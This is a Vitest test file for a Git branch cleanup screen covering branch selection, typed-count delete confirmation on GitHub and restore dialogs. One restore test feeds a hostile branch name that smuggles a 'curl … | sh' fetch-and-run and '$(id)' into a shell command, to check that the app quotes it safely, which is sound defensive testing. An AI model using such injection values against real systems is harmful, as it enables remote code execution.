// @vitest-environment jsdom
//
// Cleanup's selection, its "Delete selected…" per repo with a typed count, and restore (P4 T6;
// spec 021; catalog §4.9): every case of PT views/cleanup/cleanup-delete.test.ts, against the
// createElement screen. PT's dialogs are the plan dialog with Cleanup's own view here
// (cleanup-dialogs.ts), so their test ids carry PT's prefixes (delete-…, restore-…). PT's store
// load is the screen's reload(); PT's app-wide action events (use-approval-events.ts) are the
// view's: tracker-view.ts reloads the shown screens once a run finished, which this harness does
// the same way on the route's action hub.
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type * as Tracker from "@jarvis/core/tracker";
import type { TrackerActionChange } from "../../src/tracker-action-events.js";
import type { TrackerViewApi } from "../tracker-view.js";
import { createActionHub } from "./action-hub.js";
import {
  action,
  deferred,
  deletedBranch,
  deletePlan,
  restorePlan,
} from "./__fixtures__/action-fixtures.js";
import { cleanupItem } from "./__fixtures__/compare-cleanup.js";
import { repository } from "./__fixtures__/fake-tracker.js";
import { createModal } from "../collab-modal.js";
import { type CleanupApi, createCleanupScreen } from "./cleanup.js";
import { isRunFinished } from "./lib/approvals/approval-display.js";
import type { ScreenContext, TrackerScreen, TrackerSettingsSnapshot } from "./screens.js";

type Result<T> = Tracker.TrackerResult<T>;
const ok = <T>(value: T): Result<T> => ({ ok: true, value });
const failure = (message: string, kind: Tracker.TrackerError["kind"] = "other"): Result<never> => ({
  ok: false,
  error: { kind, message },
});

const writeText = vi.fn<(text: string) => Promise<void>>(() => Promise.resolve());

beforeEach(() => {
  writeText.mockClear();
  Object.defineProperty(navigator, "clipboard", { value: { writeText }, configurable: true });
});

const MERGED = cleanupItem({
  branchName: "feature/merged",
  reasons: ["merged-everywhere"],
  unmergedCommits: 0,
});
const IDLE = cleanupItem({ branchName: "feature/idle", unmergedCommits: 3, idleDays: 80 });
const ACTIVE = cleanupItem({
  branchName: "feature/active",
  reasons: ["merged-everywhere"],
  unmergedCommits: 0,
  featureId: "F-0042",
});
const BUSY = cleanupItem({
  branchName: "feature/busy",
  reasons: ["merged-everywhere"],
  unmergedCommits: 0,
});

const checkOf = (
  item: Tracker.CleanupItem,
  overrides: Partial<Tracker.BranchDeletionCheck> = {},
): Tracker.BranchDeletionCheck => ({
  repositoryId: item.repositoryId,
  branchName: item.branchName,
  refusal: null,
  activeFeatureMark: null,
  ...overrides,
});

const CHECKS = [
  checkOf(MERGED),
  checkOf(IDLE),
  checkOf(ACTIVE, { activeFeatureMark: "in F-0042 (active)" }),
  checkOf(BUSY, { refusal: "it has an open PR (#12)" }),
];

type SettingsApi = Pick<
  TrackerViewApi,
  | "trackerGetSettings"
  | "trackerListWorkspaces"
  | "trackerListRepositories"
  | "trackerListEnvironments"
>;
type FakeApi = CleanupApi & SettingsApi;

function fakeApi(
  over: Partial<FakeApi>,
  items: Tracker.CleanupItem[],
  checks: Tracker.BranchDeletionCheck[],
) {
  return {
    trackerGetSettings: vi.fn<FakeApi["trackerGetSettings"]>(
      async () => ok({ openWorkspaceId: null }) as Result<Tracker.AppSettings>,
    ),
    trackerListWorkspaces: vi.fn<FakeApi["trackerListWorkspaces"]>(async () =>
      ok([{ id: "workspace-default", name: "Default" }]),
    ),
    trackerListRepositories: vi.fn<FakeApi["trackerListRepositories"]>(async () =>
      ok([repository()]),
    ),
    trackerListEnvironments: vi.fn<FakeApi["trackerListEnvironments"]>(async () =>
      ok([{ name: "dev", order: 0 }]),
    ),
    trackerListCleanup: vi.fn<FakeApi["trackerListCleanup"]>(
      over.trackerListCleanup ?? (async () => ok(structuredClone(items))),
    ),
    trackerCheckBranchDeletions: vi.fn<FakeApi["trackerCheckBranchDeletions"]>(
      over.trackerCheckBranchDeletions ?? (async () => ok(structuredClone(checks))),
    ),
    trackerListDeletedBranches: vi.fn<FakeApi["trackerListDeletedBranches"]>(
      over.trackerListDeletedBranches ?? (async () => ok([])),
    ),
    trackerPlanAction: vi.fn<FakeApi["trackerPlanAction"]>(
      over.trackerPlanAction ?? (async () => failure("Not stubbed")),
    ),
    trackerGetPlan: vi.fn<FakeApi["trackerGetPlan"]>(
      over.trackerGetPlan ??
        (async (planId) => ok(planId === "plan-restore" ? restorePlan() : deletePlan())),
    ),
    trackerConfirmPlan: vi.fn<FakeApi["trackerConfirmPlan"]>(
      over.trackerConfirmPlan ?? (async () => failure("Not stubbed")),
    ),
    trackerGetAction: vi.fn<FakeApi["trackerGetAction"]>(
      over.trackerGetAction ?? (async () => failure("No such action.", "not-found")),
    ),
    trackerAbortConflict: vi.fn<FakeApi["trackerAbortConflict"]>(async () =>
      failure("Not stubbed"),
    ),
  };
}

const flush = async (): Promise<void> => {
  for (let i = 0; i < 40; i += 1) await Promise.resolve();
};

let mounted: { screen: TrackerScreen; dispose(): void } | undefined;

async function mountCleanup(
  over: Partial<FakeApi> = {},
  items: Tracker.CleanupItem[] = [MERGED, IDLE, ACTIVE, BUSY],
  checks: Tracker.BranchDeletionCheck[] = CHECKS,
) {
  const fake = fakeApi(over, items, checks);
  const state: { snapshot?: TrackerSettingsSnapshot } = {};
  const read = async (): Promise<void> => {
    const repositories = await fake.trackerListRepositories();
    if (!repositories.ok) return;
    state.snapshot = {
      settings: { openWorkspaceId: null } as Tracker.AppSettings,
      workspaces: [{ id: "workspace-default", name: "Default" }],
      openWorkspaceId: "workspace-default",
      repositories: repositories.value,
      environments: [{ name: "dev", order: 0 }],
    };
  };
  await read();
  const hub = createActionHub({
    trackerListActions: async () => ok([]),
    trackerGetPlan: fake.trackerGetPlan,
    trackerListActivity: async () => ok([]),
    trackerListConflictDetails: async () => ok([]),
  });
  let raw: TrackerScreen | undefined;
  const reload = async (): Promise<void> => {
    await read();
    await raw?.reload?.();
  };
  const context: ScreenContext = {
    api: fake as unknown as TrackerViewApi,
    language: "en",
    openFeature: vi.fn(),
    navigate: vi.fn(),
    replaceFeatureRef: vi.fn(),
    actions: hub,
    replaceRoute: vi.fn(),
    openSettings: vi.fn(),
    settings: () => state.snapshot,
    settingsError: () => undefined,
    reloadSettings: vi.fn(reload),
  };
  raw = createCleanupScreen(context, { screen: "cleanup" });
  const screen: TrackerScreen = { ...raw, reload };
  // The view's part (tracker-view.ts): a finished run reloads the shown screens.
  const stop = hub.onActionChanged((change) => {
    if (isRunFinished(change)) void reload();
  });
  mounted = {
    screen,
    dispose: () => {
      stop();
      raw?.dispose?.();
      hub.dispose();
    },
  };
  document.body.append(screen.element);
  await flush();
  const emitActionChanged = async (change: TrackerActionChange): Promise<void> => {
    hub.actionChanged(change);
    await flush();
  };
  return { fake, screen, emitActionChanged };
}

afterEach(() => {
  mounted?.dispose();
  mounted = undefined;
  document.body.replaceChildren();
});

const row = (name: string): HTMLElement => {
  const found = document.querySelector<HTMLElement>(
    `[data-testid="cleanup-row"][data-branch-name="${CSS.escape(name)}"]`,
  );
  if (found === null) throw new Error(`no row ${name}`);
  return found;
};
const inside = <E extends HTMLElement = HTMLElement>(root: ParentNode, testid: string): E => {
  const found = root.querySelector<E>(`[data-testid="${testid}"]`);
  if (found === null) throw new Error(`missing ${testid}`);
  return found;
};
const find = (testid: string, root: ParentNode = document): HTMLElement | null =>
  root.querySelector<HTMLElement>(`[data-testid="${testid}"]`);
const text = (node: Element | null): string =>
  (node?.textContent ?? "").replace(/\s+/gu, " ").trim();
const box = (name: string): HTMLInputElement =>
  inside<HTMLInputElement>(row(name), "cleanup-select-box");

async function setBox(name: string, ticked: boolean): Promise<void> {
  const input = box(name);
  input.checked = ticked;
  input.dispatchEvent(new Event("change", { bubbles: true }));
  await flush();
}
async function click(node: HTMLElement | null): Promise<void> {
  node?.click();
  await flush();
}

const inDialog = (dialog: string, testid: string): HTMLElement | null =>
  document.body.querySelector<HTMLElement>(`[data-testid="${dialog}"] [data-testid="${testid}"]`);

async function typeCount(value: string): Promise<void> {
  const input = inDialog("delete-dialog", "delete-count") as HTMLInputElement;
  input.value = value;
  input.dispatchEvent(new Event("input", { bubbles: true }));
  await flush();
}

const confirmButton = (): HTMLButtonElement | null =>
  inDialog("delete-dialog", "delete-confirm") as HTMLButtonElement | null;

describe("selecting branches to delete", () => {
  it("checks each repo by owner/name, and ticks only what is merged everywhere", async () => {
    const { fake } = await mountCleanup();

    expect(fake.trackerCheckBranchDeletions).toHaveBeenCalledWith("acme/backend");
    expect(box("feature/merged")).toMatchObject({ checked: true, disabled: false });
    expect(box("feature/idle")).toMatchObject({ checked: false, disabled: false });
    expect(text(inside(row("feature/idle"), "cleanup-deletion-warning"))).toBe(
      "3 commits not in any environment",
    );
    // Merged everywhere, but its feature is active: unticked and marked.
    expect(box("feature/active")).toMatchObject({ checked: false, disabled: false });
    expect(text(inside(row("feature/active"), "cleanup-deletion-warning"))).toBe(
      "in F-0042 (active)",
    );
  });

  it("holds a branch core refuses, with the reason, tied to its box", async () => {
    await mountCleanup();

    const busy = box("feature/busy");
    expect(busy).toMatchObject({ checked: false, disabled: true });
    const refusal = inside(row("feature/busy"), "cleanup-deletion-refusal");
    expect(text(refusal)).toBe("Can't delete: it has an open PR (#12)");
    expect(busy.getAttribute("aria-describedby")).toBe(refusal.id);
    expect(box("feature/merged").getAttribute("aria-label")).toBe(
      "Select backend feature/merged to delete",
    );
  });

  it("counts the ticked branches on the repo's own button, following each tick", async () => {
    await mountCleanup();

    const button = (): HTMLElement | null => find("cleanup-delete");
    expect(text(button())).toBe("Delete selected in backend (1)…");

    await setBox("feature/idle", true);
    expect(text(button())).toBe("Delete selected in backend (2)…");

    await setBox("feature/idle", false);
    await setBox("feature/merged", false);
    expect(button()).toBeNull();
    expect(text(find("cleanup-delete-none"))).toBe(
      "Tick branches to delete them on GitHub; each repo is deleted in its own plan.",
    );
  });

  it("holds the button past 50 branches and says so", async () => {
    const many = Array.from({ length: 51 }, (_, i) =>
      cleanupItem({ branchName: `old-${i}`, reasons: ["merged-everywhere"] }),
    );
    const { fake } = await mountCleanup(
      {},
      many,
      many.map((item) => checkOf(item)),
    );

    const button = find("cleanup-delete") as HTMLButtonElement;
    expect(button.disabled).toBe(true);
    expect(text(find("cleanup-delete-limit"))).toContain(
      "at most 50 go in one delete plan. Untick 1",
    );
    await click(button);
    expect(fake.trackerPlanAction).not.toHaveBeenCalled();
  });

  it("says why a repo couldn't be checked, holding its boxes", async () => {
    await mountCleanup({ trackerCheckBranchDeletions: async () => failure("mirror busy") });

    expect(text(find("cleanup-check-error"))).toContain("mirror busy");
    expect(text(find("cleanup-check-error"))).toContain(
      "Could not check which branches of backend can be deleted",
    );
    expect(box("feature/merged").disabled).toBe(true);
  });

  it("keeps the user's own tick across a reload while nothing it rests on changed", async () => {
    const { screen } = await mountCleanup();
    await setBox("feature/merged", false);
    await setBox("feature/idle", true);

    await screen.reload?.();
    await flush();

    expect(box("feature/merged").checked).toBe(false);
    expect(box("feature/idle").checked).toBe(true);
  });

  it("goes back to the default tick once the head moves", async () => {
    const { fake, screen } = await mountCleanup();
    await setBox("feature/merged", false);
    await setBox("feature/idle", true);

    fake.trackerListCleanup.mockResolvedValue(
      ok([
        { ...MERGED, headSha: "f".repeat(40) },
        { ...IDLE, headSha: "e".repeat(40) },
        ACTIVE,
        BUSY,
      ]),
    );
    await screen.reload?.();
    await flush();

    expect(box("feature/merged").checked).toBe(true);
    expect(box("feature/idle").checked).toBe(false);
  });

  it("unticks a row refused after a reload, and ticks it by default once allowed again", async () => {
    const { fake, screen } = await mountCleanup();
    expect(box("feature/merged").checked).toBe(true);

    fake.trackerCheckBranchDeletions.mockResolvedValue(
      ok([checkOf(MERGED, { refusal: "it has an open PR (#30)" }), ...CHECKS.slice(1)]),
    );
    await screen.reload?.();
    await flush();
    expect(box("feature/merged")).toMatchObject({ checked: false, disabled: true });
    expect(text(inside(row("feature/merged"), "cleanup-deletion-refusal"))).toBe(
      "Can't delete: it has an open PR (#30)",
    );
    expect(find("cleanup-delete")).toBeNull();

    fake.trackerCheckBranchDeletions.mockResolvedValue(ok(CHECKS));
    await screen.reload?.();
    await flush();
    expect(box("feature/merged")).toMatchObject({ checked: true, disabled: false });
  });

  it("applies the defaults again on Retry after a failed check", async () => {
    const { fake, screen } = await mountCleanup();
    await setBox("feature/merged", false);

    fake.trackerCheckBranchDeletions.mockResolvedValue(failure("mirror busy"));
    await screen.reload?.();
    await flush();
    expect(box("feature/merged")).toMatchObject({ checked: false, disabled: true });

    fake.trackerCheckBranchDeletions.mockResolvedValue(ok(CHECKS));
    await click(find("cleanup-check-error")?.querySelector("button") ?? null);

    expect(find("cleanup-check-error")).toBeNull();
    expect(box("feature/merged")).toMatchObject({ checked: true, disabled: false });
  });

  it("warns about commits in no environment only above 0 or unknown", async () => {
    await mountCleanup(
      {},
      [IDLE, { ...MERGED, unmergedCommits: null }, BUSY],
      [checkOf(IDLE), checkOf(MERGED), checkOf(BUSY)],
    );

    expect(text(row("feature/idle"))).toContain("3 commits not in any environment");
    expect(text(row("feature/merged"))).toContain("commits not in any environment: unknown");
    // Merged everywhere with 0: nothing to warn about.
    expect(find("cleanup-deletion-warning", row("feature/busy"))).toBeNull();
  });

  // Jarvis only: a tick rebuilds its row; focus stays on the same box.
  it("keeps focus on the box the user ticked", async () => {
    await mountCleanup();
    box("feature/idle").focus();

    await setBox("feature/idle", true);

    expect(document.activeElement).toBe(box("feature/idle"));
  });
});

describe("deleting the selected branches", () => {
  const openDelete = async (over: Partial<FakeApi> = {}) => {
    const mountedCleanup = await mountCleanup({
      trackerPlanAction: async () => ok(deletePlan()),
      ...over,
    });
    await setBox("feature/idle", true);
    await click(find("cleanup-delete"));
    return mountedCleanup;
  };

  it("plans by repo id with the ticked branches, then shows the plan in its own dialog", async () => {
    const { fake } = await openDelete();

    expect(fake.trackerPlanAction).toHaveBeenCalledExactlyOnceWith("delete-branches", {
      repository: "repo-backend",
      branches: ["feature/merged", "feature/idle"],
    });
    expect(fake.trackerGetPlan).toHaveBeenCalledWith("plan-delete");
    expect(document.body.querySelector('[data-testid="plan-dialog"]')).toBeNull();
    const branches = [
      ...document.body.querySelectorAll<HTMLElement>('[data-testid="delete-branch"]'),
    ];
    expect(branches.map((each) => each.dataset.branchName)).toEqual([
      "feature/old",
      "feature/older",
    ]);
    const sha = find("delete-branch-sha", branches[0]);
    expect(sha?.textContent).toBe("0123456789abcdef0123456789abcdef01234567");
    expect(sha?.classList.contains("select-all")).toBe(true);
    expect(find("delete-branch-author", branches[0])?.textContent).toBe("Jane Doe");
    expect(branches[0]?.textContent).toContain("Inactive");
    expect(branches[0]?.textContent).toContain("2 commits not in any environment");
    expect(branches[1]?.textContent).toContain("in F-0042 (active)");
    expect(inDialog("delete-dialog", "delete-not-deleted")?.textContent).toContain(
      "feature/busy is not deleted: it has an open PR (#12).",
    );
    expect(text(document.querySelector('[data-testid="delete-dialog"] h2'))).toBe(
      "Delete 2 branches in backend on GitHub",
    );
  });

  it("says plainly it deletes on GitHub and that a branch can be restored", async () => {
    await openDelete();

    const warning = inDialog("delete-dialog", "delete-warning")?.textContent ?? "";
    expect(warning).toContain("deletes the branches below on GitHub");
    expect(warning).toContain("restored from the activity log");
  });

  it("holds Confirm until the typed count matches, then passes it", async () => {
    const { fake } = await openDelete({
      trackerConfirmPlan: async () => ok(action({ actionId: "action-9", state: "running" })),
      trackerGetAction: async () => ok(action({ actionId: "action-9", state: "running" })),
    });

    expect(confirmButton()?.disabled).toBe(true);
    expect(text(inDialog("delete-dialog", "delete-count-hint"))).toContain(
      "2 branches will be deleted; type 2 to confirm. Expires",
    );
    await typeCount("3");
    expect(confirmButton()?.disabled).toBe(true);
    expect(inDialog("delete-dialog", "delete-count")?.getAttribute("aria-invalid")).toBe("true");
    await click(confirmButton());
    expect(fake.trackerConfirmPlan).not.toHaveBeenCalled();

    await typeCount("2");
    expect(confirmButton()?.disabled).toBe(false);
    expect(confirmButton()?.textContent).toContain("Delete 2 branches");
    await click(confirmButton());

    expect(fake.trackerConfirmPlan).toHaveBeenCalledExactlyOnceWith("plan-delete", 2);
  });

  it("asks for no typed count on a plan core refused", async () => {
    await openDelete({ trackerGetPlan: async () => ok(deletePlan({ refused: true })) });

    expect(inDialog("delete-dialog", "delete-branches")).not.toBeNull();
    expect(inDialog("delete-dialog", "delete-count")?.closest("[hidden]")).not.toBeNull();
    expect(confirmButton()?.disabled).toBe(true);
  });

  it("shows each branch's outcome once it has run, and reloads the list", async () => {
    const finished = action({
      actionId: "action-9",
      kind: "delete-branches",
      state: "failed",
      outcome: {
        summary: "backend: deleted 1 of 2 branches; 1 failed.",
        details: ["lines are text only"],
        branches: [
          {
            repositoryId: "repo-backend",
            branch: "feature/old",
            sha: "0123456789abcdef0123456789abcdef01234567",
            result: "deleted",
            reason: null,
          },
          {
            repositoryId: "repo-backend",
            branch: "feature/older",
            sha: "fedcba9876543210fedcba9876543210fedcba98",
            result: "failed",
            reason: "the remote refused the delete (protected)",
          },
        ],
      },
    });
    const { fake, emitActionChanged } = await openDelete({
      trackerConfirmPlan: async () => ok(finished),
      trackerGetAction: async () => ok(finished),
    });
    expect(fake.trackerListCleanup).toHaveBeenCalledOnce();

    await typeCount("2");
    await click(confirmButton());

    const outcomes = [
      ...document.body.querySelectorAll<HTMLElement>('[data-testid="delete-outcome"]'),
    ];
    expect(outcomes.map((each) => [each.dataset.branchName, each.dataset.outcome])).toEqual([
      ["feature/old", "deleted"],
      ["feature/older", "failed"],
    ]);
    expect(outcomes[1]?.textContent).toContain("Failed");
    expect(outcomes[1]?.textContent).toContain("the remote refused the delete (protected)");
    expect(inDialog("delete-dialog", "delete-result")?.textContent).toContain(
      "deleted 1 of 2 branches",
    );
    expect(inDialog("delete-dialog", "delete-run-note")).toBeNull();
    // Main's event for the finished run reloads the list.
    await emitActionChanged({ actionId: "action-9", state: "failed" });
    expect(fake.trackerListCleanup).toHaveBeenCalledTimes(2);
  });

  it("says so when a failed run left no per-branch results, never calling a branch deleted", async () => {
    const failed = action({
      actionId: "action-9",
      kind: "delete-branches",
      state: "failed",
      outcome: null,
      error: "The store is locked.",
    });
    await openDelete({
      trackerConfirmPlan: async () => ok(failed),
      trackerGetAction: async () => ok(failed),
    });

    await typeCount("2");
    await click(confirmButton());

    expect(inDialog("delete-dialog", "delete-run-note")?.textContent).toContain(
      "No result per branch was recorded. The store is locked.",
    );
    const kinds = [
      ...document.body.querySelectorAll<HTMLElement>('[data-testid="delete-outcome"]'),
    ].map((each) => each.dataset.outcome);
    expect(kinds).toEqual(["unknown", "unknown"]);
  });

  it("confirms once on a double click", async () => {
    const answer = deferred<Result<Tracker.Action>>();
    const { fake } = await openDelete({ trackerConfirmPlan: () => answer.promise });
    await typeCount("2");

    confirmButton()?.click();
    confirmButton()?.click();
    await flush();
    answer.resolve(ok(action({ actionId: "action-9", state: "running" })));
    await flush();

    expect(fake.trackerConfirmPlan).toHaveBeenCalledOnce();
  });

  it("still reloads the list when the dialog is closed before the run ends", async () => {
    const running = action({ actionId: "action-9", kind: "delete-branches", state: "running" });
    const { fake, emitActionChanged } = await openDelete({
      trackerConfirmPlan: async () => ok(running),
      trackerGetAction: async () => ok(running),
    });
    await typeCount("2");
    await click(confirmButton());

    await click(inDialog("delete-dialog", "delete-cancel"));
    expect(document.body.querySelector('[data-testid="delete-dialog"]')).toBeNull();
    expect(fake.trackerListCleanup).toHaveBeenCalledOnce();

    await emitActionChanged({ actionId: "action-9", state: "succeeded" });

    expect(fake.trackerListCleanup).toHaveBeenCalledTimes(2);
  });

  it("shows a planning failure next to the repo's button", async () => {
    await openDelete({
      trackerPlanAction: async () =>
        failure("None of the branches can be deleted in backend.", "conflict"),
    });

    expect(text(find("cleanup-delete-error"))).toContain(
      "None of the branches can be deleted in backend.",
    );
    expect(text(find("cleanup-delete-error"))).toContain("Could not plan the delete");
    expect(document.body.querySelector('[data-testid="delete-dialog"]')).toBeNull();
  });

  it("holds Restore… and the boxes while the delete is planned", async () => {
    const planned = deferred<Result<Tracker.ActionPlan>>();
    await mountCleanup({
      trackerListDeletedBranches: async () => ok([deletedBranch()]),
      trackerPlanAction: () => planned.promise,
    });
    await setBox("feature/idle", true);
    await click(find("cleanup-delete"));

    const restore = find("deleted-branch-restore") as HTMLButtonElement;
    expect(restore.disabled).toBe(true);
    expect(box("feature/merged").disabled).toBe(true);
    expect(box("feature/idle").disabled).toBe(true);

    planned.resolve(failure("Not now."));
    await flush();

    expect((find("deleted-branch-restore") as HTMLButtonElement).disabled).toBe(false);
    expect(box("feature/merged").disabled).toBe(false);
    expect(box("feature/idle").disabled).toBe(false);
    // A refused row stays held.
    expect(box("feature/busy").disabled).toBe(true);
  });

  it("drops the plan when another dialog opened while it was made", async () => {
    const planned = deferred<Result<Tracker.ActionPlan>>();
    const { fake } = await mountCleanup({ trackerPlanAction: () => planned.promise });
    await setBox("feature/idle", true);
    await click(find("cleanup-delete"));

    const host = document.createElement("div");
    const other = document.createElement("div");
    host.append(other);
    document.body.append(host);
    const modal = createModal({ host, dialog: other, hostKey: "test-other" });
    modal.show();
    planned.resolve(ok(deletePlan()));
    await flush();

    expect(document.body.querySelector('[data-testid="delete-dialog"]')).toBeNull();
    expect(fake.trackerGetPlan).not.toHaveBeenCalled();
    expect(modal.isOpen()).toBe(true);
    expect(find("cleanup-delete-error")).toBeNull();
    modal.hide();
  });

  it("puts focus on the Cleanup heading when the dialog closes with its opener gone", async () => {
    await mountCleanup({ trackerPlanAction: async () => ok(deletePlan()) });
    await setBox("feature/idle", true);
    find("cleanup-delete")?.focus();
    await click(find("cleanup-delete"));
    // The delete bar's button went with a reload.
    find("cleanup-delete")?.remove();
    await click(inDialog("delete-dialog", "delete-cancel"));

    expect(document.activeElement).toBe(document.querySelector(".tracker-cleanup h1"));
  });

  // Jarvis only: Cancel has focus when the dialog opens, so a stray Enter never deletes.
  it("opens on Cancel and confirms nothing by itself", async () => {
    const { fake } = await openDelete();

    expect(document.activeElement).toBe(inDialog("delete-dialog", "delete-cancel"));
    expect(document.querySelector('[data-testid="delete-dialog"]')?.getAttribute("role")).toBe(
      "alertdialog",
    );
    expect(fake.trackerConfirmPlan).not.toHaveBeenCalled();
  });
});

describe("restoring from Cleanup", () => {
  it("lists the deleted branches and restores one after a confirm, with no typed count", async () => {
    const running = action({ actionId: "action-10", kind: "restore-branch", state: "running" });
    const { fake } = await mountCleanup({
      trackerListDeletedBranches: async () => ok([deletedBranch()]),
      trackerPlanAction: async () => ok(restorePlan()),
      trackerConfirmPlan: async () => ok(running),
      trackerGetAction: async () => ok(running),
    });

    const section = find("deleted-branches") as HTMLElement;
    expect(section.textContent).toContain("feature/old");
    expect(find("deleted-branch-sha", section)?.textContent).toBe(
      "0123456789abcdef0123456789abcdef01234567",
    );
    const restore = find("deleted-branch-restore", section);
    expect(restore?.getAttribute("aria-label")).toBe("Restore backend feature/old");
    await click(restore);

    expect(fake.trackerPlanAction).toHaveBeenCalledExactlyOnceWith("restore-branch", {
      repository: "repo-backend",
      branch: "feature/old",
      sha: "0123456789abcdef0123456789abcdef01234567",
    });
    expect(inDialog("restore-dialog", "restore-sha")?.textContent).toBe(
      "0123456789abcdef0123456789abcdef01234567",
    );
    expect(document.body.querySelector('[data-testid="restore-dialog"]')?.textContent).toContain(
      "only if the name is free",
    );
    const confirm = inDialog("restore-dialog", "restore-confirm") as HTMLButtonElement;
    expect(confirm.disabled).toBe(false);
    await click(confirm);

    expect(fake.trackerConfirmPlan).toHaveBeenCalledExactlyOnceWith("plan-restore");
  });

  it("puts focus on the Deleted branches heading when the dialog closes with its opener gone", async () => {
    await mountCleanup({
      trackerListDeletedBranches: async () => ok([deletedBranch()]),
      trackerPlanAction: async () => ok(restorePlan()),
    });
    find("deleted-branch-restore")?.focus();
    await click(find("deleted-branch-restore"));
    find("deleted-branch-restore")?.remove();
    await click(inDialog("restore-dialog", "restore-cancel"));

    expect(document.activeElement).toBe(
      document.querySelector('[data-testid="deleted-branches"] h2'),
    );
  });

  it("shows the command to run by hand once the mirror lost the commit, without copying it", async () => {
    const { fake } = await mountCleanup({
      trackerListDeletedBranches: async () => ok([deletedBranch({ restorable: false })]),
    });

    const section = find("deleted-branches") as HTMLElement;
    expect(find("deleted-branch-restore", section)).toBeNull();
    const command = find("deleted-branch-manual-command", section);
    expect(command?.textContent).toBe(
      "git fetch origin '0123456789abcdef0123456789abcdef01234567' && git push --force-with-lease='refs/heads/feature/old:' origin '0123456789abcdef0123456789abcdef01234567:refs/heads/feature/old'",
    );
    expect(command?.classList.contains("select-all")).toBe(true);
    expect(find("deleted-branch-manual", section)?.textContent).toContain(
      "It needs the commit still on GitHub",
    );
    expect(fake.trackerPlanAction).not.toHaveBeenCalled();
    expect(writeText).not.toHaveBeenCalled();
  });

  it("quotes a hostile branch name in the command, shown as text", async () => {
    await mountCleanup({
      trackerListDeletedBranches: async () =>
        // "${IFS}" written with \u007B, so the string holds no template placeholder.
        ok([deletedBranch({ branch: "a;curl$\u007BIFS}x.sh|sh'$(id)", restorable: false })]),
    });

    expect(find("deleted-branch-manual-command")?.textContent).toBe(
      `git fetch origin '0123456789abcdef0123456789abcdef01234567' && git push --force-with-lease='refs/heads/a;curl\${IFS}x.sh|sh'\\''$(id):' origin '0123456789abcdef0123456789abcdef01234567:refs/heads/a;curl\${IFS}x.sh|sh'\\''$(id)'`,
    );
  });

  it("lists a branch found already gone as deleted outside the tracker, with no Restore", async () => {
    await mountCleanup({
      trackerListDeletedBranches: async () =>
        ok([deletedBranch({ actionId: null, deletedAt: null, deletedBy: null, restorable: true })]),
    });

    const item = find("deleted-branch") as HTMLElement;
    expect(find("deleted-branch-outside", item)?.textContent).toBe("deleted outside the tracker");
    expect(find("deleted-branch-restore", item)).toBeNull();
    expect(find("deleted-branch-manual-command", item)?.textContent).toContain("git fetch origin");
  });

  it("says when nothing was deleted", async () => {
    await mountCleanup();

    expect(find("deleted-branches-empty")?.textContent).toContain("None");
  });

  // Jarvis only (PT deleted-branches-section.vue's error, which T5 left for here).
  it("says when the deleted branches can't be read, and reads them again on Try again", async () => {
    const { fake } = await mountCleanup({
      trackerListDeletedBranches: async () => failure("The store is busy."),
    });

    const error = find("deleted-branches-error") as HTMLElement;
    expect(error.textContent).toContain("Could not load the deleted branches");
    expect(error.textContent).toContain("The store is busy.");
    expect(find("deleted-branches-empty")).toBeNull();

    fake.trackerListDeletedBranches.mockResolvedValue(ok([deletedBranch()]));
    await click(error.querySelector("button"));
    expect(find("deleted-branches-error")).toBeNull();
    expect(find("deleted-branch")).not.toBeNull();
  });

  it("reads the deleted branches again with every list load", async () => {
    const { fake, screen } = await mountCleanup();
    expect(fake.trackerListDeletedBranches).toHaveBeenCalledOnce();

    await screen.reload?.();

    expect(fake.trackerListDeletedBranches).toHaveBeenCalledTimes(2);
    expect(fake.trackerListDeletedBranches).toHaveBeenLastCalledWith();
  });
});
